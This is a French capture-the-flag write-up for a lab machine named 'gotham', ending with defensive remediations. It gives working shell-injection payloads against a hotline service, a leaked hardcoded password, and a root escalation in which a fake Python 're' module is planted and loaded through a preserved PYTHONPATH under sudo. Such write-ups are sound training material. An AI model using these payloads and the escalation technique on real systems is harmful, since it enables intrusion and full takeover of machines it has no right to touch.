Batman's Secret

Catégorie : pwn / injection / privilege escalation

Difficulté : easy

Cible : 10.10.0.6 (gotham)

Objectif : récupérer le user.txt puis le root.txt

Flag : <EPI{...}>

Résumé de la chaîne d'exploitation
Scan Nmap (Ports 21, 22, 3000 ouverts)
  └─> FTP anonyme
        └─> Récupération de `alert.py`
              └─> Analyse du code source
                    ├─> Mot de passe hardcodé
                    └─> OS Command Injection
                          └─> Accès au service Hotline (3000)
                                └─> RCE en tant que `bruce`
                                      └─> Énumération des privilèges sudo
                                            └─> NOPASSWD Python + PYTHONPATH conservé
                                                  └─> Hijacking du module `re`
                                                        └─> Code Python exécuté en root
                                                              └─> Lecture de `/root/root.txt`
                                                                    🏁

Techniques utilisées

Reconnaissance réseau (scan de ports/services)

Énumération FTP

Accès FTP anonyme

Analyse de code source statique

Fuite de credentials hardcodés

OS Command Injection

Exécution de commandes à distance (RCE)

Énumération locale des privilèges

Élévation de privilèges via sudo

Python module hijacking via PYTHONPATH

Lecture d'un fichier protégé par root

Outils utilisés

nmap, ftp, nc, cat, find, sudo, python3

1. Reconnaissance — scan Nmap
nmap -sC -sV 10.10.0.6

PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -rwxr-xr-x    1 0        0            1115 Jul 23 13:42 alert.py
|_drwxrwxrwx    1 0        0            4096 Jul 23 13:42 logs [NSE: writeable]
22/tcp   open  ssh     OpenSSH 10.0p2 Debian
3000/tcp open  unknown
| fingerprint-strings:
|       Gotham Hotline: Identify yourself.


Analyse : Le scan révèle trois services exposés.

Le port 22/tcp héberge SSH, mais aucun identifiant n'est encore disponible. Il sera donc mis de côté.

Le port 21/tcp est particulièrement intéressant : l'accès FTP anonyme est autorisé et le serveur expose un script Python ainsi qu'un répertoire logs inscriptible.

Enfin, le port 3000/tcp correspond à une application personnalisée, avec un message indiquant une fonctionnalité de type hotline. Le fichier alert.py récupéré sur FTP constitue donc un indice évident pour comprendre ce service.

2. Énumération FTP & récupération du code source
2.1 Connexion FTP anonyme
ftp 10.10.0.6

Connected to 10.10.0.6.
Name (10.10.0.6:kali): anonymous
331 Please specify the password.
Password:
230 Login successful.


On liste ensuite les fichiers disponibles :

ls

-rwxr-xr-x    1 0        0            1115 Jul 23 13:42 alert.py
drwxrwxrwx    1 0        0            4096 Jul 23 13:42 logs


Le script peut être récupéré avec :

get alert.py


Technique : L'accès FTP anonyme constitue une mauvaise configuration permettant à un utilisateur non authentifié de récupérer des fichiers normalement non destinés à être publics.

Le fichier alert.py est particulièrement intéressant puisqu'il semble correspondre au service exposé sur le port 3000.

2.2 Analyse du code source
cat alert.py


Extrait pertinent :

data = conn.recv(1024).strip().decode()

if data == "G0th4mN33dsTh3B4t!":
    conn.send(b'Authorized signal. What is the emergency?\n$> ')


Analyse : Le code contient directement le secret utilisé pour authentifier les utilisateurs auprès de la hotline.

Il s'agit d'une fuite de credentials par hardcoded secret : toute personne ayant accès au code source peut récupérer le mot de passe.

Identifiants obtenus :

Hotline : G0th4mN33dsTh3B4t!

3. Exploitation de l'OS Command Injection
3.1 Identification de la vulnérabilité

Un autre extrait du script est particulièrement intéressant :

alert_text = conn.recv(1024).strip().decode()
os.system("bash -c 'echo %s > /opt/hotline/logs/report.txt'" % alert_text)


Analyse : L'entrée utilisateur est directement concaténée dans une commande exécutée par bash.

L'application ne sépare donc pas les données utilisateur de la commande système.

Le problème est notamment lié à l'utilisation de :

os.system(...)


avec une chaîne construite à partir d'une entrée contrôlée par l'utilisateur.

Les caractères spéciaux du shell permettent de sortir de la commande echo initialement prévue et d'enchaîner une nouvelle commande.

3.2 Test de l'injection

Connexion au service :

nc 10.10.0.6 3000


Authentification :

G0th4mN33dsTh3B4t!


Le service répond :

Authorized signal. What is the emergency?
$>


Payload de test :

x'; id > /opt/hotline/logs/test.txt; echo '


Réponse :

Alert received. Mobilizing Knightfall Protocol.
Batmobile deployed.


Le résultat de id est ensuite récupéré par FTP :

cd logs
get test.txt

cat test.txt

uid=1000(bruce) gid=1000(bruce) groups=1000(bruce)


Analyse : L'injection permet désormais d'exécuter des commandes arbitraires sur la machine.

Le processus s'exécute sous l'utilisateur bruce.

Accès obtenu :

Utilisateur : bruce
UID : 1000


Le répertoire FTP logs, accessible en écriture, sert ici de canal de retour pour récupérer la sortie des commandes exécutées à distance.

4. Énumération locale — fausses pistes

Une fois l'exécution de commandes obtenue, plusieurs vecteurs classiques d'élévation de privilèges sont testés.

4.1 Sudo
sudo -l


Le résultat révèle finalement un privilège particulièrement intéressant :

Matching Defaults entries for bruce on gotham:
    mail_badpass, env_keep+=PYTHONPATH, use_pty

User bruce may run the following commands on gotham:
    (root) NOPASSWD: /usr/bin/python3 /opt/scanner/gotham_scanner.py


Analyse : Cette information constitue le principal vecteur d'élévation.

bruce peut exécuter le script Python en tant que root sans fournir de mot de passe.

Plus important encore, la configuration :

env_keep+=PYTHONPATH


permet de conserver la variable d'environnement PYTHONPATH lors de l'exécution via sudo.

Cette combinaison est dangereuse lorsqu'un script Python privilégié importe des modules dont le chemin de recherche peut être influencé.

4.2 SUID
find / -perm -4000 -type f 2>/dev/null


Résultat :

/usr/bin/mount
/usr/bin/passwd
/usr/bin/umount
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/su
/usr/bin/chsh
/usr/bin/sudo
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign


Analyse : Aucun binaire SUID inhabituel ou directement exploitable n'est identifié.

Les binaires présents correspondent essentiellement à des composants classiques du système.

Leçon : l'énumération SUID est utile pour identifier rapidement des chemins d'élévation, mais il faut prioriser les permissions sudo lorsqu'un droit NOPASSWD intéressant est présent.

4.3 Utilisateurs locaux
cat /etc/passwd


Extrait pertinent :

root:x:0:0:root:/root:/bin/bash
bruce:x:1000:1000::/home/bruce:/bin/bash


Analyse : L'utilisateur bruce possède un shell interactif et constitue bien le compte intermédiaire obtenu lors de l'exploitation de la hotline.

Le compte root possède son répertoire personnel dans /root, où se trouve le flag final.

5. Analyse du script privilégié

Le script ciblé par sudo est :

/opt/scanner/gotham_scanner.py


Il appartient à root :

ls -la /opt/scanner/gotham_scanner.py

-rwxr-xr-x 1 root root 1462 Jul 23 13:42 /opt/scanner/gotham_scanner.py


Le répertoire contient uniquement :

/opt/scanner:
total 20
drwxr-xr-x 1 root root 4096 Jul 23 13:42 .
drwxr-xr-x 1 root root 4096 Aug 27 09:32 ..
-rwxr-xr-x 1 root root 1462 Jul 23 13:42 gotham_scanner.py


Analyse : Le script lui-même n'est pas modifiable par bruce.

Il faut donc exploiter son comportement plutôt que modifier directement le fichier.

Le contenu montre deux imports :

import time
import re


Le module re est utilisé plus loin :

res = re.search(r"(crime|misdeed|violence)", d)


Le contrôle de PYTHONPATH devient alors intéressant : Python peut rechercher un module re dans un répertoire placé dans cette variable.

6. Élévation de privilèges — Python PYTHONPATH hijacking
6.1 Vérification de l'écriture dans /tmp

Depuis la RCE obtenue précédemment :

x'; touch /tmp/test && ls -l /tmp/test > /opt/hotline/logs/tmp.txt; echo '


Résultat :

-rw-rw-r-- 1 bruce bruce 0 Sep 15 09:02 /tmp/test


Analyse : bruce peut écrire dans /tmp.

Ce répertoire peut donc être utilisé pour placer un module Python contrôlé par l'utilisateur.

6.2 Création d'un faux module re

Un fichier /tmp/re.py est créé avec :

import os
os.system("id > /opt/hotline/logs/pwned.txt")


La création peut être effectuée depuis la primitive de command injection :

x'; printf 'import os\nos.system("id > /opt/hotline/logs/pwned.txt")\n' > /tmp/re.py; echo '


Analyse : Le code contenu dans re.py est exécuté dès que le module est importé.

Le script privilégié contient précisément :

import re


et la variable PYTHONPATH peut être contrôlée.

6.3 Déclenchement du module sous root

Le script est exécuté avec :

PYTHONPATH=/tmp sudo /usr/bin/python3 /opt/scanner/gotham_scanner.py


Via la primitive d'injection :

x'; PYTHONPATH=/tmp sudo /usr/bin/python3 /opt/scanner/gotham_scanner.py > /opt/hotline/logs/scanner_result.txt 2>&1; echo '


Le résultat est récupéré par FTP :

get pwned.txt


Puis :

cat pwned.txt


Résultat :

uid=0(root) gid=0(root) groups=0(root)


Analyse : L'élévation de privilèges est confirmée.

Le re.py contrôlé par bruce a été chargé par Python et son code a été exécuté dans le contexte du processus lancé par sudo.

La présence de :

env_keep+=PYTHONPATH


a donc transformé le droit sudo sur le script en primitive d'exécution de code arbitraire en tant que root.

7. Récupération du flag root

Le module contrôlé est finalement modifié pour lire le fichier protégé :

import os
os.system("cat /root/root.txt > /opt/hotline/logs/root.txt")

def search(*args):
    return None


La fonction search() est nécessaire car le programme appelle ensuite :

re.search(...)


Le fichier est ensuite exécuté avec :

PYTHONPATH=/tmp sudo /usr/bin/python3 /opt/scanner/gotham_scanner.py


Le contenu de /root/root.txt est alors copié dans le répertoire accessible via FTP.

Récupération :

get root.txt


Puis :

cat root.txt

<EPI{...}>


🏁 Challenge validé.

Remédiations (bonnes pratiques défensives)

FTP anonyme : désactiver l'accès anonyme lorsqu'il n'est pas strictement nécessaire et ne jamais exposer de fichiers contenant du code source sensible.

Répertoire FTP logs en écriture globale : supprimer les permissions 777 et utiliser des permissions minimales permettant uniquement les opérations nécessaires au service.

Credentials hardcodés : ne jamais stocker de mots de passe directement dans le code source. Utiliser des variables d'environnement correctement protégées ou un gestionnaire de secrets.

OS Command Injection : ne jamais concaténer directement une entrée utilisateur dans une commande shell. Ici, open() suffit pour écrire le rapport ; l'utilisation d'un shell n'est pas nécessaire.

os.system() : éviter l'exécution de commandes shell lorsque des API Python natives existent. Lorsque l'appel système est indispensable, utiliser subprocess avec shell=False et des arguments séparés.

Configuration sudo dangereuse : éviter env_keep+=PYTHONPATH pour des commandes exécutées avec des privilèges élevés. Les variables d'environnement contrôlables par l'utilisateur doivent être filtrées.

Sudo NOPASSWD sur Python : ne jamais autoriser directement un interpréteur comme /usr/bin/python3 à exécuter un script root sans s'assurer que son environnement d'exécution et toutes ses dépendances sont strictement contrôlés.

Python module hijacking : utiliser des chemins d'importation contrôlés et éviter de conserver des variables comme PYTHONPATH provenant de l'environnement utilisateur lors d'une exécution privilégiée.

Principe du moindre privilège : le scanner devrait être exécuté avec un compte dédié non privilégié si ses fonctionnalités ne nécessitent pas les droits root.